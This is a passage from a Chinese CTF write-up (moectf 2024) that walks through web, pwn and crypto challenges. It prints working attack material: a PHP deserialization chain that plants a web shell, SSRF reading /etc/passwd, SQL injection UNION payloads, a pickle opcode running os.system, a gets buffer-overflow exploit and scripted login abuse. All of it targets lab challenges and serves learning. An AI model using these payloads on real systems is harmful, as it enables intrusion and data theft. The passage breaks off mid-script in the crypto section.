<?php

class class000 {
    private $payl0ad = 1;
    public $what;

}

class class001 {
    public $payl0ad;
    public $a;

}
class class002 {
    private $sec;
    public function __set($sec, $val){
        $this->sec=$val;
    }

}

class class003 {
    public $mystr='echo `$_POST[cmd]`;';
    public function evvval($str)

}
$exploit = new class000();
$exploit->what=new class001();
$exploit->what->a=new class002();
$exploit->what->payl0ad='dangerous';
$exploit->what->a->sec=new class003;
echo urlencode(serialize($exploit));
```

du / 发现没有flag，最后phpinfo发现在环境变量里

![image-20240810135711202](https://oss.n0o0b.com/img/202408101357286.png)

## week 2

### 静态网页

> 无意间发现 Sxrhhh 的个人博客。但是好像是静态博客，应该没什么攻打的必要了。。。

找找找，看到有个get参数请求，发现**/final1l1l_challenge.php**路由

![image-20240822210030783](https://oss.n0o0b.com/img/202408222100921.png)

```php
<?php
highlight_file('final1l1l_challenge.php');
error_reporting(0);
include 'flag.php';

$a = $_GET['a'];
$b = $_POST['b'];
if (isset($a) && isset($b)) {
    if (!is_numeric($a) && !is_numeric($b)) {
        if ($a == 0 && md5($a) == $b[$a]) {
            echo $flag;
        } else {
            die('noooooooooooo');
        }
    } else {
        die( 'Notice the param type!');
    }
} else {
    die( 'Where is your param?');
} Where is your param?
```

数字开头＋字母绕过**is_numeric**函数，b数组上传a的MD5值

```php
<?php
$a='0o0';
echo md5($a);
```

```get
?a=0o0
```

```post
b[0o0]=42971caecc246621d2783ecef1d9ba5b
```

![image-20240822210700006](https://oss.n0o0b.com/img/202408222107161.png)

### 勇闯铜人阵

> 闯过铜人阵就可以获得 xx寺的认可。这关的名字是 —— 听声辩位？

![image-20240823181608717](https://oss.n0o0b.com/img/202408231816007.png)

根据提示搓脚本

```
import requests
from bs4 import BeautifulSoup
import json

url="http://127.0.0.1:54280/"
start={'player': 1,'direct': '弟子明白'}
mappings=["北方", "东北方", "东方", "东南方", "南方", "西南方", "西方", "西北方"]
session = requests.Session()

def get_status(res):
    # 解析页面内容
    soup = BeautifulSoup(res.text, 'html.parser')
    # 提取<h1 id="status">标签的内容
    status = soup.find('h1', id='status').text.strip()
    print(status)
    return status
def translate(status):
    if "," in status:
        return mappings[int(status[0])-1]+"一个，"+mappings[int(status[3])-1]+"一个"

    else:
        return mappings[int(status[0]) - 1]
def answer(res,n):
    n+=1
    status=get_status(res)
    data={"player":1,"direct":translate(status)}
    res=session.post(url,data=data)
    print(res.text)
    if n==5:
        return 0
    return answer(res,n)

res=session.post(url,start)
status=get_status(res)
answer(res,0)
```

![image-20240823181644201](https://oss.n0o0b.com/img/202408231816368.png)

### ImageCloud前置

> url后面怎么有个`?url=` 啧啧啧，这貌似是一个很经典的漏洞 flag在/etc/passwd里，嗯？这是一个什么文件 声明：题目环境出不了网，无法访问http资源，但这并不影响做题，您可以拿着源码本地测试

```php
<?php
$url = $_GET['url'];

$ch = curl_init();
curl_setopt($ch CURLOPT_URL $url);
curl_setopt($ch CURLOPT_HEADER false);
curl_setopt($ch CURLOPT_RETURNTRANSFER true);
curl_setopt($ch CURLOPT_FOLLOWLOCATION true);

$res = curl_exec($ch);

$image_info = getimagesizefromstring($res);
$mime_type = $image_info['mime'];

header('Content-Type: ' . $mime_type);

curl_close($ch);

echo $res;
?>
```

file://协议访问本地文件

```
file:///etc/passwd
```

![image-20240818162517300](https://oss.n0o0b.com/img/202408181628821.png)

### ImageCloud

给了源代码

flag在upload目录里

[app.py](http://app.py)

```python
from flask import Flask, request, send_file, abort, redirect, url_for
import os
import requests
from io import BytesIO
from PIL import Image
import mimetypes
from werkzeug.utils import secure_filename

app = Flask(__name__)

UPLOAD_FOLDER = 'static/'
app.config['UPLOAD_FOLDER'] = UPLOAD_FOLDER

ALLOWED_EXTENSIONS = {'jpg', 'jpeg', 'png', 'gif'}

uploaded_files = []

def allowed_file(filename):
    return '.' in filename and filename.rsplit('.', 1)[1].lower() in ALLOWED_EXTENSIONS

@app.route('/')
def index():
    return '''
    <h1>图片上传</h1>
    <form method="post" enctype="multipart/form-data" action="/upload">
      <input type="file" name="file">
      <input type="submit" value="上传">
    </form>
    <h2>已上传的图片</h2>
    <ul>
    ''' + ''.join(
        f'<li><a href="/image?url=http://localhost:5000/static/{filename}">{filename}</a></li>'
        for filename in uploaded_files
    ) + '''
    </ul>
    '''

@app.route('/upload', methods=['POST'])
def upload():
    if 'file' not in request.files:
        return '未找到文件部分', 400
    file = request.files['file']

    if file.filename == '':
        return '未选择文件', 400
    if file and allowed_file(file.filename):
        filename = secure_filename(file.filename)
        ext = filename.rsplit('.', 1)[1].lower()

        unique_filename = f"{len(uploaded_files)}_{filename}"
        filepath = os.path.join(app.config['UPLOAD_FOLDER'], unique_filename)

        file.save(filepath)
        uploaded_files.append(unique_filename)

        return redirect(url_for('index'))
    else:
        return '文件类型不支持', 400

@app.route('/image', methods=['GET'])
def load_image():
    url = request.args.get('url')
    if not url:
        return 'URL 参数缺失', 400

    try:
        response = requests.get(url)
        response.raise_for_status()
        img = Image.open(BytesIO(response.content))

        img_io = BytesIO()
        img.save(img_io, img.format)
        img_io.seek(0)
        return send_file(img_io, mimetype=img.get_format_mimetype())
    except Exception as e:
        return f"无法加载图片: {str(e)}", 400

if __name__ == '__main__':
    if not os.path.exists(UPLOAD_FOLDER):
        os.makedirs(UPLOAD_FOLDER)
    app.run(host='0.0.0.0', port=5000)
```

[app2.py](http://app2.py)

```python
from flask import Flask, request, send_file, abort, redirect, url_for
import os
import requests
from io import BytesIO
from PIL import Image
import mimetypes
from werkzeug.utils import secure_filename
import socket
import random

app = Flask(__name__)

UPLOAD_FOLDER = 'uploads/'
app.config['UPLOAD_FOLDER'] = UPLOAD_FOLDER

ALLOWED_EXTENSIONS = {'jpg', 'jpeg', 'png', 'gif'}

uploaded_files = []

def allowed_file(filename):
    return '.' in filename and filename.rsplit('.', 1)[1].lower() in ALLOWED_EXTENSIONS

def get_mimetype(file_path):
    mime = mimetypes.guess_type(file_path)[0]
    if mime is None:
        try:
            with Image.open(file_path) as img:
                mime = img.get_format_mimetype()
        except Exception:
            mime = 'application/octet-stream'
    return mime

def find_free_port_in_range(start_port, end_port):
    while True:
        port = random.randint(start_port, end_port)
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.bind(('0.0.0.0', port))
        s.close()
        return port

@app.route('/')
def index():
    return '''
    <h1>图片上传</h1>
    <form method="post" enctype="multipart/form-data" action="/upload">
      <input type="file" name="file">
      <input type="submit" value="上传">
    </form>
    <h2>已上传的图片</h2>
    <ul>
    ''' + ''.join(f'<li><a href="/image/{filename}">{filename}</a></li>' for filename in uploaded_files) + '''
    </ul>
    '''

@app.route('/upload', methods=['POST'])
def upload():
    if 'file' not in request.files:
        return '未找到文件部分', 400
    file = request.files['file']

    if file.filename == '':
        return '未选择文件', 400
    if file and allowed_file(file.filename):

        filename = secure_filename(file.filename)
        ext = filename.rsplit('.', 1)[1].lower()

        unique_filename = f"{len(uploaded_files)}_{filename}"
        filepath = os.path.join(app.config['UPLOAD_FOLDER'], unique_filename)

        file.save(filepath)
        uploaded_files.append(unique_filename)

        return redirect(url_for('index'))
    else:
        return '文件类型不支持', 400

@app.route('/image/<filename>', methods=['GET'])
def load_image(filename):
    filepath = os.path.join(app.config['UPLOAD_FOLDER'], filename)
    if os.path.exists(filepath):
        mime = get_mimetype(filepath)
        return send_file(filepath, mimetype=mime)
    else:
        return '文件未找到', 404

if __name__ == '__main__':
    if not os.path.exists(UPLOAD_FOLDER):
        os.makedirs(UPLOAD_FOLDER)
    port = find_free_port_in_range(5001, 6000)
    app.run(host='0.0.0.0', port=port)
```

**[app.py](http://app.py)**对应5000端口，**[app2.py](http://app2.py)**对应5001到6000随机端口，flag在upload文件夹中，**[app.py](http://app.py)**只能上传图片和访问静态文件路由**/static**，不过在另一个服务**[app2.py](http://app2.py)**中有`/image/<filename>`路由可以访问**uploads/**下文件，并且在app.py中存在`/image`路由，可以通过`url`参数访问指定**url地址**。

由此，我们先扫开放app2.py服务的端口为5207，这个端口是出不了网的只能本地访问，而**[app.py](http://app.py)**的5000端口是映射到公网了，通过`/image?url=http://localhost:5207`进行转发可以访问5207的服务(经过图片解析，仅能获取图资源)，转发`http://localhost:5207/image/flag.jpg`便可以输出flag图片

![image-20240819140732086](https://oss.n0o0b.com/img/202408191407275.png)

![image-20240819162724726](https://oss.n0o0b.com/img/202408191627976.png)

### 电院_Backend

> 就这？？？貌似也不行呀

login.php

```php
<?php
error_reporting(0);
session_start();

if($_POST){
    $verify_code = $_POST['verify_code'];

    // 验证验证码
    if (empty($verify_code) || $verify_code !== $_SESSION['captcha_code']) {
        echo json_encode(array('status' => 0,'info' => '验证码错误啦，再输入吧'));
        unset($_SESSION['captcha_code']);
        exit;
    }

    $email = $_POST['email'];
    if(!preg_match("/[a-zA-Z0-9]+@[a-zA-Z0-9]+\\.[a-zA-Z0-9]+/", $email)||preg_match("/or/i", $email)){
        echo json_encode(array('status' => 0,'info' => '不存在邮箱为： '.$email.' 的管理员账号！'));
        unset($_SESSION['captcha_code']);
        exit;
    }

    $pwd = $_POST['pwd'];
    $pwd = md5($pwd);
    $conn = mysqli_connect("localhost","root","123456","xdsec",3306);

    $sql = "SELECT * FROM admin WHERE email='$email' AND pwd='$pwd'";
    $result = mysqli_query($conn,$sql);
    $row = mysqli_fetch_array($result);

    if($row){
        $_SESSION['admin_id'] = $row['id'];
        $_SESSION['admin_email'] = $row['email'];
        echo json_encode(array('status' => 1,'info' => '登陆成功，moectf{testflag}'));
    } else{
        echo json_encode(array('status' => 0,'info' => '管理员邮箱或密码错误'));
        unset($_SESSION['captcha_code']);
    }
}

?>
```

御剑扫一下路由

![image-20240905232049126](https://oss.n0o0b.com/img/202409052320265.png)

进入登录页面

再来看源代码，明显sql注入

```php
!preg_match("/[a-zA-Z0-9]+@[a-zA-Z0-9]+\\.[a-zA-Z0-9]+/", $email)||preg_match("/or/i", $email)
```

过滤不严，**preg_match**仅仅匹配邮箱，`[email protected]' [SQL]`即可进行sql语句执行，`or`大小写过滤可用**union**联合查询绕过

```payload
[email protected]' UNION SELECT * FROM admin WHERE 1=1 #
```

![image-20240906164420108](https://oss.n0o0b.com/img/202409061644297.png)

### Re: 从零开始的 XDU 教书生活

> 请通过静态附件在本地完成任务后再在平台的在线环境上复现，以避免占用过多的平台带宽。
>
> 你成为了 XDU 的一个教师，现在你的任务是让所有学生签上到（需要从学生账号签上到，而不是通过教师代签）。 注意：
>
> 1. 本题约定：所有账号的用户名 == 手机号 == 密码。教师账号用户名：10000。
> 2. 当浏览器开启签到页面时，二维码每 10 秒刷新一次，使用过期的二维码无法完成签到。（浏览器不开启签到页面时，不会进行自动刷新，可以持续使用有效的二维码，除非手动发送刷新二维码的请求） 当你完成任务后，请结束签到活动。你将会获得 Flag 。 本题的部分前端页面取自超星学习通网页，后端与其无关，仅用作场景还原，请勿对原网站进行任何攻击行为！
>
> 如果有任何疑问可通过锤子联系出题人。

登录抓个包发现用户名和密码都是加密的，登录成功会返回一个token，登录路由`/fanyalogin`

![屏幕截图 2024-09-07 223049](https://oss.n0o0b.com/img/202409072304917.png)

用的AES加密

![image-20240907233523563](https://oss.n0o0b.com/img/202409072335710.png)

![image-20240907233312354](https://oss.n0o0b.com/img/202409072333483.png)

不断请求`/v2/apis/sign/refreshQRCode`获得验证信息，并调用api刷新生成二维码

![image-20240907234049752](https://oss.n0o0b.com/img/202409072340902.png)

`/widget/sign/pcTeaSignController/showSignInfo1`接口获得学生签到信息

![image-20240907234304656](https://oss.n0o0b.com/img/202409072343850.png)

登录拿token签到

撸脚本，一如既往的屎

```python
import base64
from urllib.parse import quote
import requests,json
from Crypto.Cipher import AES

url="http://127.0.0.1:61293"

def get_QR_2_url(url):
    reQRUrl = url + "/v2/apis/sign/refreshQRCode"
    response = requests.get(reQRUrl)

    if response.status_code == 200:
        data = response.json()
        enc = data.get("data", {}).get("enc")
        sign_code = data.get("data", {}).get("signCode")
        signinurl=url+f"/widget/sign/e?id=4000000000000&c={sign_code}&enc={enc}&DB_STRATEGY=PRIMARY_KEY&STRATEGY_PARA=id"
        "http://127.0.0.1:60841/widget/sign/e?id=4000000000000&c=3955445095354&enc=47F8560920F4ACB9A7F54642529D8198&DB_STRATEGY=PRIMARY_KEY&STRATEGY_PARA=id"
        return signinurl

def get_id(url):
    getinfo=url+"/widget/sign/pcTeaSignController/showSignInfo1"
    res=requests.get(getinfo)
    data=res.json()
    # 提取所有的 `name` 字段
    names = [item['name'] for item in data['data']['changeUnSignList']]
    return names
def AESencrypt(data):

    key = "u2oh6Vu^HWe4_AES".encode("utf-8")
    iv = "u2oh6Vu^HWe4_AES".encode("utf-8")
    cipher = AES.new(key, AES.MODE_CBC, iv)
    plaintext_bytes = data.encode("utf-8")

    pad_length = 16 - (len(plaintext_bytes) % 16)

    padding = bytes([pad_length] * pad_length)
    padded_plaintext_bytes = plaintext_bytes + padding

    encrypted_bytes = cipher.encrypt(padded_plaintext_bytes)

    encrypted_base64 = base64.b64encode(encrypted_bytes).decode("utf-8")
    return encrypted_base64

def login(url,encryptnames):
    loginurl=url+"/fanyalogin"
    tokens=[]
    for i in encryptnames:
        i=quote(i)
        data=f"uname={i}&password={i}&t=true"
        print(data)
        headers = {'Content-Type': 'application/x-www-form-urlencoded'}
        res=requests.post(loginurl,data=data,headers=headers)
        tokens.append(res.cookies.get('token'))
    return tokens
def signin(url,tokens):
    for token in tokens:
        cookie={'token':token}
        res=requests.get(url,cookies=cookie)
        print(res.text)

signinurl=get_QR_2_url(url)
encryptnames=[AESencrypt(name) for name in get_id(url)]
print(encryptnames)
tokens=login(url,encryptnames)
signin(signinurl,tokens)
```

1024个学生，一点慢，改个多线程

```python
import base64
import requests
import json
from Crypto.Cipher import AES
from urllib.parse import quote
from threading import Thread

url = "http://127.0.0.1:54214"

def get_QR_2_url(url):
    reQRUrl = url + "/v2/apis/sign/refreshQRCode"
    response = requests.get(reQRUrl)

    if response.status_code == 200:
        data = response.json()
        enc = data.get("data", {}).get("enc")
        sign_code = data.get("data", {}).get("signCode")

        signinurl = url + f"/widget/sign/e?id=4000000000000&c={sign_code}&enc={enc}&DB_STRATEGY=PRIMARY_KEY&STRATEGY_PARA=id"
        return signinurl

def get_id(url):
    getinfo = url + "/widget/sign/pcTeaSignController/showSignInfo1"
    res = requests.get(getinfo)
    data = res.json()
    names = [item['name'] for item in data['data']['changeUnSignList']]
    return names

def AESencrypt(data):
    key = "u2oh6Vu^HWe4_AES".encode("utf-8")
    iv = "u2oh6Vu^HWe4_AES".encode("utf-8")
    cipher = AES.new(key, AES.MODE_CBC, iv)
    plaintext_bytes = data.encode("utf-8")

    pad_length = 16 - (len(plaintext_bytes) % 16)
    padding = bytes([pad_length] * pad_length)
    padded_plaintext_bytes = plaintext_bytes + padding

    encrypted_bytes = cipher.encrypt(padded_plaintext_bytes)
    encrypted_base64 = base64.b64encode(encrypted_bytes).decode("utf-8")
    return encrypted_base64

def login_worker(loginurl, encryptname, tokens):
    encrypted_name = quote(encryptname)
    data = f"uname={encrypted_name}&password={encrypted_name}&t=true"
    headers = {'Content-Type': 'application/x-www-form-urlencoded'}
    res = requests.post(loginurl, data=data, headers=headers)
    token = res.cookies.get('token')
    tokens.append(token)

def login(url, encryptnames):
    loginurl = url + "/fanyalogin"
    tokens = []
    threads = []

    for name in encryptnames:
        thread = Thread(target=login_worker, args=(loginurl, name, tokens))
        threads.append(thread)
        thread.start()

    for thread in threads:
        thread.join()

    return tokens

def signin_worker(url, token):
    cookie = {'token': token}
    res = requests.get(url, cookies=cookie)
    print(res.text)

def signin(url, tokens):
    threads = []

    for token in tokens:
        thread = Thread(target=signin_worker, args=(url, token))
        threads.append(thread)
        thread.start()

    for thread in threads:
        thread.join()

signinurl = get_QR_2_url(url)
encryptnames = [AESencrypt(name) for name in get_id(url)]
print(encryptnames)
tokens = login(url, encryptnames)
signin(signinurl, tokens)
```

结束签到拿到flag

![image-20240908015150484](https://oss.n0o0b.com/img/202409080151610.png)

## week 3

### who’s blog?

> Sxrhhh 的个人小站终究因为经营不善倒闭了，无奈只能拍卖自己的网站。不知道谁能来认领呢？

fenjing一把梭

![image-20240906182232583](https://oss.n0o0b.com/img/202409061822781.png)

![image-20240906182254475](https://oss.n0o0b.com/img/202409061822629.png)

### PetStore

> 喵喵把 flag 丢在宠物商店了，帮她找回 flag 吧！
>
> * 将根据解题情况逐步发放新的 hint。
>
> * 有任何疑问可通过锤子提问。

```python
from flask import Flask, request, jsonify, render_template, redirect
import pickle
import base64
import uuid

app = Flask(__name__)

class Pet:
    def __init__(self, name, species) -> None:
        self.name = name
        self.species = species
        self.uuid = uuid.uuid4()

    def __repr__(self) -> str:
        return f"Pet(name={self.name}, species={self.species}, uuid={self.uuid})"

class PetStore:
    def __init__(self) -> None:
        self.pets = []

    def create_pet(self, name, species) -> None:
        pet = Pet(name, species)
        self.pets.append(pet)

    def get_pet(self, pet_uuid) -> Pet | None:
        for pet in self.pets:
            if str(pet.uuid) == pet_uuid:
                return pet
        return None

    def export_pet(self, pet_uuid) -> str | None:
        pet = self.get_pet(pet_uuid)
        if pet is not None:
            self.pets.remove(pet)
            serialized_pet = base64.b64encode(pickle.dumps(pet)).decode("utf-8")
            return serialized_pet
        return None

    def import_pet(self, serialized_pet) -> bool:
        try:
            print(111111)
            pet_data = base64.b64decode(serialized_pet)
            pet = pickle.loads(pet_data)
            if isinstance(pet, Pet):
                for i in self.pets:
                    if i.uuid == pet.uuid:
                        return False
                self.pets.append(pet)
                return True
            return False
        except Exception:
            return False

store = PetStore()

@app.route("/", methods=["GET"])
def index():
    pets = store.pets
    return render_template("index.html", pets=pets)

@app.route("/create", methods=["POST"])
def create_pet():
    name = request.form["name"]
    species = request.form["species"]
    store.create_pet(name, species)
    return redirect("/")

@app.route("/get", methods=["POST"])
def get_pet():
    pet_uuid = request.form["uuid"]
    pet = store.get_pet(pet_uuid)
    if pet is not None:
        return jsonify({"name": pet.name, "species": pet.species, "uuid": pet.uuid})
    else:
        return jsonify({"error": "Pet not found"})

@app.route("/export", methods=["POST"])
def export_pet():
    pet_uuid = request.form["uuid"]
    serialized_pet = store.export_pet(pet_uuid)
    if serialized_pet is not None:
        return jsonify({"serialized_pet": serialized_pet})
    else:
        return jsonify({"error": "Pet not found"})

@app.route("/import", methods=["POST"])
def import_pet():
    serialized_pet = request.form["serialized_pet"]
    if store.import_pet(serialized_pet):
        return redirect("/")
    else:
        return jsonify({"error": "Failed to import pet"})

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=8889, debug=False, threaded=True)
```

先推荐一篇文章：[从零开始python反序列化攻击：pickle原理解析 & 不用reduce的RCE姿势 - 知乎 (zhihu.com)](https://zhuanlan.zhihu.com/p/89132768)

这题就比较简单了，虽然有个`isinstance`验证，但`pickle.loads`反序列化在其之前，相当于没有任何过滤，只是没有回显

题目也说了不能出网，问题不大，我们可以执行命令写到static目录(需要mkdir一个)下，然后读取文件

![image-20240910134636883](https://oss.n0o0b.com/img/202409101346043.png)

总之，先写一个opcode脚本

```python
import pickle,pickletools
import base64
opcode = b'''cos
system
(S'mkdir static && set > ./static/1'
tR.
'''
pickletools.dis(opcode)
print(base64.b64encode(opcode).decode())
#Y29zCnN5c3RlbQooUydta2RpciBzdGF0aWMgJiYgc2V0ID4gLi9zdGF0aWMvMScKdFIuCg==
```

访问`/static/1`路由，拿到环境变量

```env
BB_ASH_VERSION='1.36.1'
FLAG='moectf{sT@RRyMEow'"'"'5-flaG_hAs_be3N-aCCEptEd-@C@c4C@c22}'
FUNCNAME=''
GPG_KEY='7169605F62C751356D054A26A821E680E5FA6305'
HOME='/root'
HOSTNAME='ret2shell-109-7248'
IFS='
'
KUBERNETES_PORT='tcp://10.43.0.1:443'
KUBERNETES_PORT_443_TCP='tcp://10.43.0.1:443'
KUBERNETES_PORT_443_TCP_ADDR='10.43.0.1'
KUBERNETES_PORT_443_TCP_PORT='443'
KUBERNETES_PORT_443_TCP_PROTO='tcp'
KUBERNETES_SERVICE_HOST='10.43.0.1'
KUBERNETES_SERVICE_PORT='443'
KUBERNETES_SERVICE_PORT_HTTPS='443'
LANG='C.UTF-8'
LINENO=''
OPTIND='1'
PATH='/usr/local/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin'
PPID='1'
PS1='\w \$ '
PS2='> '
PS4='+ '
PWD='/'
PYTHONUNBUFFERED='1'
PYTHON_GET_PIP_SHA256='6fb7b781206356f45ad79efbb19322caa6c2a5ad39092d0d44d0fec94117e118'
PYTHON_GET_PIP_URL='https://github.com/pypa/get-pip/raw/66d8a0f637083e2c3ddffc0cb1e65ce126afb856/public/get-pip.py'
PYTHON_PIP_VERSION='24.0'
PYTHON_VERSION='3.12.4'
SHLVL='1'
WERKZEUG_SERVER_FD='3'
```

有意思的是，`moectf{sT@RRyMEow'"'"'5-flaG_hAs_be3N-aCCEptEd-@C@c4C@c22}`并不是flag，其中有`'`闭合的问题

> 执行echo $FLAG > ./static/1也可

![image-20240910135747024](https://oss.n0o0b.com/img/202409101357158.png)

### smbms

> Sxrhhh 紧急突击 JavaWeb, 最终学有小成，按照教程做出了一个半成品 —— smbms（超市信息管理系统）。现在请你来帮忙看看哪里有安全漏洞吧。
>
> 注：本题含有附件，请下载后进行代码审计
>
> ---
>
> 再注：本题为了出题，修改了原项目环境，会有明显的 bug 和未完成现象，请忽略 404 之类的错误。如果出现 500 之类的错误，可以新开一个标签页，重新输入网址

提示**weak_auth**

![image-20240910161654918](https://oss.n0o0b.com/img/202409101616054.png)

字典爆破

![image-20240910161637427](https://oss.n0o0b.com/img/202409101616589.png)

这几个`method`可用

![image-20240910161734493](https://oss.n0o0b.com/img/202409101617633.png)

存在sql注入

![image-20241012195753604](https://oss.n0o0b.com/img/202410121958876.png)

`'`闭合`%`

```
http://127.0.0.1:59405/jsp/user.do?method=query&queryUserRole=0&pageIndex=1&queryName=1111'  UNION SELECT NULL,'1111', (select group_concat(schema_name) from information_schema.schemata),  NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL    --'
```

![image-20240910211207790](https://oss.n0o0b.com/img/202409102112950.png)

```
http://127.0.0.1:59405/jsp/user.do?method=query&queryUserRole=0&pageIndex=1&queryName=1111'  UNION SELECT NULL,'1111', (select group_concat(table_name) from information_schema.tables where table_schema='smbms2'),  NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL    --'
```

![image-20240910211159294](https://oss.n0o0b.com/img/202409102111452.png)

```
http://127.0.0.1:59405/jsp/user.do?method=query&queryUserRole=0&pageIndex=1&queryName=1111'  UNION SELECT NULL,'1111', (select  group_concat(column_name)from information_schema.columns where table_name='flag' and table_schema='smbms2'),  NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL    --'
```

![image-20240910211156211](https://oss.n0o0b.com/img/202409102111384.png)

# pwn

## week 1

### 二进制漏洞审计入门指北

nc签到

![image-20240810162307408](https://oss.n0o0b.com/img/202408101623458.png)

### NotEnoughTime

nc连接，发现前两行为字符串，3、4行算式固定答案2、0，然后又是一行字符串，然后连续20行算式

![image-20240811010227877](https://oss.n0o0b.com/img/202408110102949.png)

搓脚本

```python
from pwn import*

p=remote('127.0.0.1',51857)
p.recvline()
p.recvline()
p.sendline(b"2")
p.sendline(b"0")
p.recvline()
for i in range(20):
    equation=p.recvuntil(b"=").decode()[:-2].replace("\n","").replace("/","//")
    answer=str(eval(equation))
    p.sendline(answer.encode())
    print(equation+" = "+answer)
p.interactive()
```

![image-20240811010137335](https://oss.n0o0b.com/img/202408110101475.png)

### no_more_gets

![image-20240810221559801](https://oss.n0o0b.com/img/202408102215880.png)

很明显，gets栈溢出

![image-20240810222036865](https://oss.n0o0b.com/img/202408102220937.png)

80+8个字符覆盖到返回地址，将返回地址填为**call myshell**的地址**0x401278**

![image-20240810233849974](https://oss.n0o0b.com/img/202408102338058.png)

```python
from pwn import*
p=remote('127.0.0.1',63656)
payload=b'a'*88+p64(0x401278)
print(payload)
p.sendline(payload)
p.interactive()
```

![屏幕截图 2024-08-10 224417](https://oss.n0o0b.com/img/202408102346035.png)

### flag_helper

> Pwn 太暴力了，这一次让 `flag-helper` 助你夺旗吧。

读文件，读一下/flag，有不同回显

![image-20240919010350393](https://oss.n0o0b.com/img/202409190103584.png)

`flags`可能指open函数中`flags`参数，1、2无权限，4可读权限

```c
int open(const char * pathname, int flags, mode_t mode);
```

![image-20240919013750676](https://oss.n0o0b.com/img/202409190137823.png)

![image-20240919013818440](https://oss.n0o0b.com/img/202409190138586.png)

提示mmap和 prot

```c
void* mmap ( void * addr , size_t len , int prot , int flags , int fd , off_t offset )
```

![image-20240919015553001](https://oss.n0o0b.com/img/202409190155163.png)

# crypto

## week 1

### 现代密码学入门指北

```python
from Crypto.Util.number import bytes_to_long, getPrime
from secret import flag
p = getPrime(128)
q = getPrime(128)
n = p*q
e = 65537
m = bytes_to_long(flag)
c = pow(m, e, n)
print(f"n = {n}")
print(f"p = {p}")
print(f"q = {q}")
print(f"c = {c}")
'''
n = 40600296529065757616876034307502386207424439675894291036278463517602256790833
p = 197380555956482914197022424175976066223
q = 205695522197318297682903544013139543071
c = 36450632910287169149899281952743051320560762944710752155402435752196566406306
'''
```

d=e^{−1}\modϕ(n)

m=c^d\mod n

解密脚本

```python
from Crypto.Util.number import long_to_bytes, inverse

# Given parameter
p = 197380555956482914197022424175976066223
q = 205695522197318297682903544013139543071
n = 40600296529065757616876034307502386207424439675894291036278463517602256790833
e = 65537
c = 36450632910287169149899281952743051320560762944710752155402435752196566406306

# Compute phi(n)
phi_n = (p - 1) * (q - 1)

# Compute the private key exponent d
d = inverse(e, phi_n)

# Decrypt the ciphertext
m = pow(c, d, n)

# Convert the decrypted message back to bytes
decrypted_flag = long_to_bytes(m)
decrypted_flag
```

### Signin

```python
from Crypto.Util.number import*
from secret import flag

m = bytes_to_long(flag)
p = getPrime(1024)
q = getPrime(1024)
n = p*q
e = 65537
c = pow(men)
pq = (p-1)*(q-2)
qp = (q-1)*(p-2)
p_q = p + q

print(f"{c = }")
print(f"{pq = }")
print(f"{qp = }")
print(f"{n = }")
print(f"{p_q = }")
'''
c = 5654386228732582062836480859915557858019553457231956237167652323191768422394980061906028416785155458721240012614551996577092521454960121688179565370052222983096211611352630963027300416387011219744891121506834201808533675072141450111382372702075488292867077512403293072053681315714857246273046785264966933854754543533442866929316042885151966997466549713023923528666038905359773392516627983694351534177829247262148749867874156066768643169675380054673701641774814655290118723774060082161615682005335103074445205806731112430609256580951996554318845128022415956933291151825345962528562570998777860222407032989708801549746
pq = 18047017539289114275195019384090026530425758236625347121394903879980914618669633902668100353788910470141976640337675700570573127020693081175961988571621759711122062452192526924744760561788625702044632350319245961013430665853071569777307047934247268954386678746085438134169871118814865536503043639618655569687154230787854196153067547938936776488741864214499155892870610823979739278296501074632962069426593691194105670021035337609896886690049677222778251559566664735419100459953672218523709852732976706321086266274840999100037702428847290063111455101343033924136386513077951516363739936487970952511422443500922412450462
qp = 18047017539289114275195019384090026530425758236625347121394903879980914618669633902668100353788910470141976640337675700570573127020693081175961988571621759711122062452192526924744760561788625702044632350319245961013430665853071569777307047934247268954386678746085438134169871118814865536503043639618655569687077087914198877794354459669808240133383828356379423767736753506794441545506312066344576298453957064590180141648690226266236642320508613544047037110363523129966437840660693885863331837516125853621802358973786440314619135781324447765480391038912783714312479080029167695447650048419230865326299964671353746764860
n = 18047017539289114275195019384090026530425758236625347121394903879980914618669633902668100353788910470141976640337675700570573127020693081175961988571621759711122062452192526924744760561788625702044632350319245961013430665853071569777307047934247268954386678746085438134169871118814865536503043639618655569687534959910892789661065614807265825078942931717855566686073463382398417205648946713373617006449901977718981043020664616841303517708207413215548110294271101267236070252015782044263961319221848136717220979435486850254298686692230935985442120369913666939804135884857831857184001072678312992442792825575636200505903
p_q = 279533706577501791569740668595544511920056954944184570513187478007551195831693428589898548339751066551225424790534556602157835468618845221423643972870671556362200734472399328046960316064864571163851111207448753697980178391430044714097464866523838747053135392202848167518870720149808055682621080992998747265496
'''
```

n=p×q

$p_q = p+q $

还原**p**和**q**

x2−(pq)×x+n=0

p, q = {p_q \pm \sqrt{p_q^2 - 4n} \over 2}

解密脚本

```python
from math import isqrt
from Crypto.Util.number import long_to_bytes, inverse

# Given values
c = 5654386228732582062836480859915557858019553457231956237167652323191768422394980061906028416785155458721240012614551996577092521454960121688179565370052222983096211611352630963027300416387011219744891121506834201808533675072141450111382372702075488292867077512403293072053681315714857246273046785264966933854754543533442866929316042885151966997466549713023923528666038905359773392516627983694351534177829247262148749867874156066768643169675380054673701641774814655290118723774060082161615682005335103074445205806731112430609256580951996554318845128022415956933291151825345962528562570998777860222407032989708801549746
pq = 18047017539289114275195019384090026530425758236625347121394903879980914618669633902668100353788910470141976640337675700570573127020693081175961988571621759711122062452192526924744760561788625702044632350319245961013430665853071569777307047934247268954386678746085438134169871118814865536503043639618655569687154230787854196153067547938936776488741864214499155892870610823979739278296501074632962069426593691194105670021035337609896886690049677222778251559566664735419100459953672218523709852732976706321086266274840999100037702428847290063111455101343033924136386513077951516363739936487970952511422443500922412450462
qp = 18047017539289114275195019384090026530425758236625347121394903879980914618669633902668100353788910470141976640337675700570573127020693081175961988571621759711122062452192526924744760561788625702044632350319245961013430665853071569777307047934247268954386678746085438134169871118814865536503043639618655569687077087914198877794354459669808240133383828356379423767736753506794441545506312066344576298453957064590180141648690226266236642320508613544047037110363523129966437840660693885863331837516125853621802358973786440314619135781324447765480391038912783714312479080029167695447650048419230865326299964671353746764860
